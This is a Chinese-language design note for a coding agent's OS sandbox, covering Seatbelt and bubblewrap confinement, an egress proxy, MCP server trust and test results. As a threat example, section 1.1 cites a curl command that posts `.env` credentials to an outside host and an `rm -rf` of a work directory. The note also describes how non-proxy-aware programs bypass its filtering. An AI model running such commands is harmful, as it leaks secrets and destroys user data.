# 操作系统沙箱与网络边界

> 切片：S37（依赖 S36 权限引擎）
> 日期：2026-11-14
> 验证基线：`make verify` 1691 passed / 4 skipped / 49 deselected；DeepSeek 真实端点 6 次请求（两次调用，单次 ≤5）

## 1 现状与目标

### 1.1 S36 留下的接缝

S36 把"要不要问用户"变成了统一判定：`PermissionEngine.authorize` 在
`Agent.before_tool_call` 上给出 allow / ask / deny，`full` 模式下 `ask` 直接放行。
被放行的 `bash` 之后由 `LocalShellOperations.exec` 用当前用户权限
`bash -c <command>` 执行：

- `packages/braid-coding-agent/src/braid_coding_agent/tools/bash.py`
- `packages/braid-coding-agent/src/braid_coding_agent/tools/operations.py:189-249`

也就是说：**权限引擎是一句话，不是一个边界**。一条被批准的 `curl -d @.env https://...`
可以带走全部凭证；一条被批准的 `rm -rf ~/work` 会真的删掉。README 当时写着"本项目不
内置沙箱"，切成 S37 要补的正是这一层。

`ShellOperations` 协议是现成的接缝：`exec(command, cwd, on_data=, timeout=, signal=, env=)`
只描述"跑一条命令并流式交出输出"。沙箱要做的只是**在同一条命令前面加几个参数**。

### 1.2 三家工具的沙箱形状

| 产品 | macOS | Linux | 网络 | 默认 | 边界不可用时 |
|---|---|---|---|---|---|
| Claude Code | Bash 沙箱（需显式开启） | 同 | 沙箱内受限 | 关闭 | — |
| Codex CLI | Seatbelt（`sandbox-exec`） | bubblewrap（bundled 或系统） | 独立策略轴，默认关 | 开启 | 警告后改用 bundled bwrap |
| OpenCode | 不做沙箱 | 不做沙箱 | 无 | — | 官方建议用容器 |
| Braid（本切片） | Seatbelt | bubblewrap | 本地出口代理 + 内核只留回环 | 关闭 | **拒绝启动** |

三家共同的结论只有两条：沙箱与审批是两条独立的轴；沙箱默认值必须是"已知状态"，
不能是"看运气"。Braid 取"默认关闭 + 开启后失败即停"，理由见 3.4。

### 1.3 本次补齐的能力

- `SandboxSettings` 与 `NetworkPolicy`：模式、后端、网络策略、允许/拒绝域名、额外可写目录。
- 后端探测：`sandbox-exec` / `bwrap` 各跑一次最小调用，失败给出安装/修复建议。
- macOS Seatbelt profile 生成；Linux bubblewrap argv 生成。
- `EgressProxy`：本地 HTTP 代理，按域名放行，拒绝记录回到工具结果。
- `SandboxOperations`：包装 `LocalShellOperations`，把边界装进 `ShellOperations`。
- `bash` 结果的 `sandbox` 字段与拒绝原因；REPL `/sandbox`。
- MCP 服务器首次连接的风险确认与信任记录。

## 2 实现

### 2.1 文件地图

| 文件 | 改动 |
|---|---|
| `sandbox/policy.py` | 新增：`SandboxSettings` / `NetworkPolicy` / 域名归一与匹配 |
| `sandbox/backend.py` | 新增：`SandboxBackend`、`probe_seatbelt` / `probe_bubblewrap`、`detect_backend`、`SandboxUnavailableError` |
| `sandbox/seatbelt.py` | 新增：SBPL profile 生成（基础策略 / 读 / 写 / 网络四段） |
| `sandbox/bubblewrap.py` | 新增：`bwrap` argv 生成 |
| `sandbox/proxy.py` | 新增：`EgressProxy`、`NetworkDenial` |
| `sandbox/operations.py` | 新增：`SandboxOperations`、`SandboxInfo`、`build_sandbox_operations` |
| `sandbox/__init__.py` | 新增：对外只导出装配入口与数据类型 |
| `tools/operations.py` | `LocalShellOperations(shell, prefix=...)`：沙箱只是命令前面多几个 argv |
| `tools/bash.py` | `sandbox` 参数；结果加 `sandbox` 字段与 `[sandbox] network requests denied` 提示 |
| `tools/__init__.py` | `create_encoding_tools(..., sandbox=)` |
| `config.py` | `[sandbox]` 解析与校验、`AgentConfig.sandbox`、`replace_sandbox` |
| `cli.py` | `--sandbox` / `--sandbox-allow-domain`、启动装配与失败关闭、`--trust-mcp`、MCP 信任门 |
| `session/agent_session.py` | `sandbox` 参数与属性 |
| `modes/repl.py`、`modes/repl_commands.py` | `/sandbox` |
| `mcp/config.py`、`mcp/trust.py` | `trusted` 字段、指纹与信任表 |
| `README.md`、`plan/PARITY.md` | S37 状态与安全说明 |

新增测试：`tests/sandbox/{test_policy,test_seatbelt_profile,test_bubblewrap_argv,test_backend,
test_proxy,test_sandbox_operations}.py`、`test_config_sandbox.py`、`tests/cli/test_sandbox.py`、
`tests/cli/test_mcp_trust.py`、`tests/cli/test_sandbox_live.py`、`fixtures/scripts/s37_*.json`。
既有契约同步：`tests/repl/test_commands.py`（命令表多一条）、`tests/cli/test_mcp_cli.py`
（公共参数加 `--trust-mcp`）。

### 2.2 执行链路

```mermaid
flowchart TD
    A[模型发出 bash 调用] --> B[PermissionEngine.authorize]
    B -->|deny| C[is_error 工具结果]
    B -->|allow| D[SandboxOperations.exec]
    D --> E{有没有内核后端}
    E -->|network-only| F[LocalShellOperations]
    E -->|workspace-write / read-only| G[sandbox-exec -p profile / bwrap argv]
    F --> H[子进程：env 注入 HTTP_PROXY + BRAID_SANDBOX]
    G --> H
    H --> I[输出流回 bash 工具]
    I --> J[take_denials 取代理拒绝记录]
    J --> K[工具结果文本 + structuredContent.sandbox]
```

### 2.3 后端探测：为什么不是 `which`

`shutil.which("sandbox-exec")` 在本机返回 `/usr/bin/sandbox-exec`，但任何 profile 都应用
不了：

```text
$ sandbox-exec -p '(version 1)(allow default)' /usr/bin/true
sandbox-exec: sandbox_apply: Operation not permitted   # 退出码 71
```

用 ctypes 直接调 `libsandbox.dylib` 的 `sandbox_init` 得到同一结果，说明不是 CLI 的问题
（macOS 27 / 虚拟化 / App Sandbox 都会禁止嵌套）。只查文件存在，等于把"沙箱已生效"
写成一句谎话。所以每个后端都跑一次真实的最小调用：

| 平台 | 探测命令 | 判据 |
|---|---|---|
| macOS | `sandbox-exec -p "(version 1)(allow default)" /usr/bin/true` | 退出码 0 |
| Linux | `bwrap --unshare-user --unshare-net --ro-bind / / /bin/true` | 退出码 0 且 stderr 不含用户命名空间错误 |

失败时 `SandboxUnavailableError` 带后端名、原始 stderr 首行与修复建议，CLI 翻成退出码 1。

### 2.4 Seatbelt profile 的四段

```text
(version 1)
(deny default)                     ← 白名单起点
[基础] process-exec/fork、signal、/dev/null、sysctl 读、目录服务、pty
[读]   (allow file-read*) 或逐条 subpath（read = "all" | "workspace"）
[写]   (allow file-write* (subpath 工作区/临时目录/writable_paths))
       (deny file-write-unlink ... 工作区目录本身)
[网络] (deny network*)  或  (allow network-outbound (remote ip "127.0.0.1:<port>"))
```

基础段照抄 Chrome 与 Codex 的已验证集合（sysctl 白名单、`com.apple.system.opendirectoryd.libinfo`
用于 `expanduser`、pty 用于交互式命令）。少一条的症状是"命令莫名失败"，不是"沙箱没生效"，
所以这一段宁可宽一点。

写段是真正的边界：工作区、临时目录（含 `TMPDIR`）与 `writable_paths`。临时目录必须带，
否则 `mktemp`、编译器中间文件、pip 构建目录全部以 `Permission denied` 结束。
`/dev/null` 单独放行：命令往它丢日志是常态。

网络段只放行代理端口：`(remote ip "127.0.0.1:<port>")` 与 `localhost:<port>` 各一条。
定位到端口而不是"整个回环"，是为了让"绕过代理直连本机其它服务"也不成立。

`network = "deny"` 也走这条路：出口只剩代理端口，代理把所有请求回 403 并记下原因。
强度不变（除代理外零出口），但模型拿得到"为什么被拒"，而不是一个没有原因的
connect 失败。只有在没有代理时（`network = "allow"` 之外不会发生）才退回
`(deny network*)`。

### 2.5 bubblewrap 与 Linux 的网络两难

```text
bwrap --unshare-user --unshare-pid --unshare-uts --unshare-ipc --unshare-cgroup-try
      --die-with-parent --new-session [--unshare-net]
      --ro-bind / / --dev /dev --proc /proc --tmpfs /tmp
      --bind <workspace> <workspace> [--bind <extra> <extra>]
      --chdir <cwd> --
```

`--ro-bind / /` 先挂只读根，再把工作区 bind 回来——顺序反了就是"全盘可写"，测试
`test_root_is_read_only_and_workspace_is_bound_back` 钉住这个顺序。

网络只能二选一：`--unshare-net` 全断（强边界），或共享宿主网络命名空间靠代理环境变量
（协作式）。要在新 netns 里访问宿主代理需要 veth 与 `CAP_NET_ADMIN`，bwrap 没有这条路。
Braid 的选择是把差别说清楚而不是假装没有：`network = "proxy"` 时
`SandboxInfo.note` 写明"域名过滤依赖代理环境变量，需要硬边界请设 deny"，CLI 启动时把这句
打到 stderr，`/sandbox` 也会显示。

### 2.6 出口代理

`EgressProxy` 是一个最小的 HTTP 代理：

- `CONNECT host:port`：先按策略判定，放行就建 TCP 隧道并回 200，此后只搬字节（不做 MITM，
  看不到加密内容）；拒绝直接回 403。
- absolute-form（`GET http://host/path`）：改写请求行为 origin-form、去掉
  `Proxy-Connection`、强制 `Connection: close`，再原样转发。
- 判定：`deny_domains` 先判，再按 `mode`（`deny` 全断 / `proxy` 按允许列表 / `allow` 不过滤）。
  允许列表为空时放行——"全关"由 `mode = "deny"` 表达，两者不能混成一个状态。
- 拒绝记录（host/port/method/reason）在 `take_denials()` 里被取走，交给 `bash` 结果。

为什么不设 `NO_PROXY`：一条"回环不走代理"的例外等于给域名判定留一条静默旁路。需要访问
本机服务时把主机加进允许列表，规则只有一套。

### 2.7 结果面：模型看到什么

`bash` 的 `structuredContent` 增加一段：

```json
"sandbox": {
  "mode": "network-only", "backend": "none", "filesystem": "unconfined",
  "network": "deny", "proxy": "http://127.0.0.1:61542",
  "note": "仅出口过滤：文件系统不受限，代理只拦得住遵守 HTTP(S)_PROXY 的程序",
  "network_denials": [{"host": "example.com", "port": 80, "method": "GET",
                       "reason": "网络策略为 deny（example.com:80）"}]
}
```

有拒绝时正文追加一段可行动的说明（域名、原因、怎么放行）。模型的下一回合因此有信息，
不必重试同一条命令——真实端点实测里它确实改成了文字说明。

### 2.8 MCP 服务器：外部进程不在沙箱里

MCP 服务器由 `McpRuntime` 直接 `create_subprocess_exec`，既不在 Seatbelt/bwrap 里，
也不经过权限引擎（权限判定发生在**工具调用**上，而服务器从启动那刻就在跑）。所以
"能不能启动它"必须单独问一次：

- `mcp.json` 条目写 `"trusted": true` → 直接连；
- `--trust-mcp` → 本次运行全部信任，不落盘；
- 终端里回答 `y` → 记进 `~/.braid/agent/mcp_trust.json`，指纹是 `command + args + cwd`
  的 sha256，参数一变就重新问；
- 无终端且未确认 → **不连接**，stderr 说明怎么确认。

### 2.9 配置与失败关闭

```toml
[sandbox]
mode = "off"            # off | network-only | workspace-write | read-only
backend = "auto"        # auto | seatbelt | bubblewrap
network = "proxy"       # deny | proxy | allow
read = "all"            # all | workspace
allow_domains = ["api.deepseek.com"]
deny_domains = ["*.internal.example"]
writable_paths = ["/tmp/build"]
executable = "/opt/homebrew/bin/bwrap"
```

未知字段、非法枚举、非字符串数组、空 `executable` 都在 `load_config` 阶段报错并指出键名。
`mode = "network-only"` 配 `network = "allow"` 直接拒绝——那等于"打开沙箱但什么都不做"。
四个失败关闭入口：

1. 请求内核沙箱而后端探测失败 → 退出码 1，不创建会话文件；
2. 代理拒绝的连接 → 403 + 记录，命令拿不到数据；
3. 未确认信任的 MCP 服务器 → 不启动；
4. 代理端口绑定失败 → 装配期抛错（`build_sandbox_operations` 里 `start()` 会失败）。

## 3 设计取舍与 Agent 知识

### 3.1 边界放在 `ShellOperations`，不放在工具里

七个内建工具都是工厂函数，MCP 工具与扩展工具根本不经过它们。把检查塞进 `bash.execute`
只能管住 `bash`。`LocalShellOperations` 是**所有**命令执行的必经点，加一个 `prefix`
参数就把沙箱装上了，超时/取消/杀进程组的逻辑仍然只有一份。

### 3.2 读全盘，写白名单

把读也收窄，`git` 读不到 `~/.gitconfig`、`ssh` 读不到 known_hosts、Python 找不到自己的
标准库缓存；用户看到的是"沙箱一开，什么都跑不动"，于是关掉沙箱——比不提供更糟。
Codex 同样选择全盘读。凭证的**读**由权限引擎的路径规则负责（`**/.env`、`~/.ssh/**`
默认 deny），两条边界各管一件事。

### 3.3 `network-only` 是诚实的第三档

没有内核后端的机器上，只有两个选项是不完整的：关掉沙箱，或让 `bash` 完全不可用。
`network-only` 提供中间档——文件不受限，出口仍按域名过滤——并且 `SandboxInfo` 明写
`filesystem = "unconfined"`、`note` 说明代理只拦得住守规矩的程序。**把协作式过滤说成
安全边界，比不做过滤更危险**，所以每处出口（启动 stderr、`/sandbox`、工具结果）都要
带这句话。

### 3.4 默认关闭，开启后失败即停

默认开启会让 macOS 27（`sandbox_apply: Operation not permitted`）与没装 bwrap 的
Linux 直接起不来——一个"最新系统上打不开"的工具。默认关闭 + 显式开启 + 开启后失败
关闭，把选择权交给用户，同时保证"用户以为自己在笼子里"这件事不会发生。

### 3.5 拒绝必须是数据，不是日志

`is_error=True` 只告诉模型"失败了"。带上域名、端口与规则，模型才能自己改方案。
这与 S36 的结论是同一条：边界的存在方式，是它拒绝时交出的那份数据。

### 3.6 信任的粒度是"命令 + 参数 + 目录"

按名字记信任会被 `npx foo` → `npx foo --allow-everything` 绕过；按二进制哈希记又会在
升级时反复打扰。`command + args + cwd` 的指纹是这两者之间最省事的一档。

## 4 验证

### 4.1 本阶段测试

```bash
TMPDIR="$(mktemp -d /Users/roy/Workspace/ppi-tmp/s37-stage-XXXXXX)" uv run pytest -q \
  packages/braid-coding-agent/tests/sandbox \
  packages/braid-coding-agent/tests/test_config_sandbox.py \
  tests/cli/test_sandbox.py tests/cli/test_mcp_trust.py \
  tests/cli/test_mcp_cli.py packages/braid-coding-agent/tests/repl/test_commands.py
# 177 passed, 4 skipped in 10.11s
```

4 个 skip 是 `test_sandbox_enforcement.py` 的内核验收用例：它们只在后端可用时运行，
本机探测失败所以跳过，skip 消息里写明 `sandbox_apply: Operation not permitted`。

其中代理与 CLI 用例是真的走回环 socket 与子进程：放行、403、CONNECT 隧道、拒绝记录、
`/sandbox` 的输出都是实测，不是断言"函数被调用过"。

### 4.2 全量

```bash
TMPDIR="$(mktemp -d /Users/roy/Workspace/ppi-tmp/s37-verify-final-XXXXXX)" make verify
# uv run ruff check .            → All checks passed!
# uv run ruff format --check .   → 290 files already formatted
# uv run pyright                 → 0 errors, 0 warnings, 0 informations
# uv run pytest -q               → 1691 passed, 4 skipped, 49 deselected in 82.56s
```

基线是 S36 的 1585 passed / 47 deselected，本次新增 106 项测试与 2 项真实端点用例。

### 4.3 真实端点实测

```bash
TMPDIR="$(mktemp -d /Users/roy/Workspace/ppi-tmp/s37-live-XXXXXX)" \
  uv run --env-file .env pytest tests/cli/test_sandbox_live.py -m network -q -s
# allow 用例通过：bash 退出码 0、正文含 401（无 Authorization 头的端点响应）、
# network_denials 为空 —— 说明"放行"这条路真的连出去了
# deny 用例失败（断言过严：curl 不带 -f 时 403 也是退出码 0）
# 1 failed, 1 passed in 4.94s

TMPDIR="$(mktemp -d /Users/roy/Workspace/ppi-tmp/s37-live2-XXXXXX)" \
  uv run --env-file .env pytest \
  tests/cli/test_sandbox_live.py::test_live_denied_egress_reaches_the_model -m network -q -s
# [live] requests=2 total=2 deny final='这次请求未成功：curl 被沙箱网络策略拦截（example.com:80 被拒绝），没有返回 any 网页内容。'
# 1 passed in 2.84s
```

provider 是 `deepseek/deepseek-flash`，凭证来自工作区 `.env` 的 `DEEPSEEK_API_KEY`，
由 `uv run --env-file .env` 注入进程环境，代码不读 `.env`；`OPENAI_API_KEY` 是占位值，
没有向 OpenAI 端点发请求。两次调用共 6 次模型请求，单次调用都在 5 次上限内
（`spend()` 在模块级计数，每个进程预留 2 次、按 `turn_start` 补齐）。

第一次调用里 deny 用例失败在我自己的判据上：`curl` 不带 `-f` 时 403 的退出码仍是 0，
`isError` 为假。数据本身已经证明拒绝生效（`network_denials` 里有 `example.com:80`），
改成断言正文里的 `braid network policy` 与域名之后单跑通过。这个教训写进 3.5：
**判据要落在"请求到没到"，不是"命令算不算失败"。**

## 5 尚未覆盖的场景与已知限制

- **内核沙箱未在本机跑通**：macOS 27 禁止应用任何 Seatbelt profile（`sandbox_apply:
  Operation not permitted`，直接调 `libsandbox` 同样失败）。profile 与 argv 由单元测试
  固定，探测失败路径由真实进程验证；三条验收场景写成了
  `test_sandbox_enforcement.py`，在允许沙箱的机器上会自动运行，本机跳过。手工复核命令
  见 `docs/user_docs/os-sandbox.md` 第 10 节。
- Linux 的 `network = "proxy"` 无法把域名过滤变成内核边界（见 2.5）。
- 代理是协作式的：不读 `HTTP_PROXY` 的程序可以绕过；`workspace-write` 下绕不过内核
  只放行代理端口这一层。
- `network = "proxy"` 时不设 `NO_PROXY`：访问本机服务也要走允许列表。
- 只有 `bash` 进沙箱。`read`/`write`/`edit`/`grep`/`find`/`ls` 仍由权限引擎管，
  它们不产生子进程，但也没有内核边界（S38 的文件检查点在另一条轴上）。
- MCP 服务器与扩展注册的 Python 代码不在沙箱内，只靠信任确认。
- `writable_paths` 里的目录若不存在，Seatbelt 仍会写规则（无害），bwrap 会跳过绑定。
- Windows 首版要求在 WSL2 内运行；原生 AppContainer 沙箱留给后续切片。
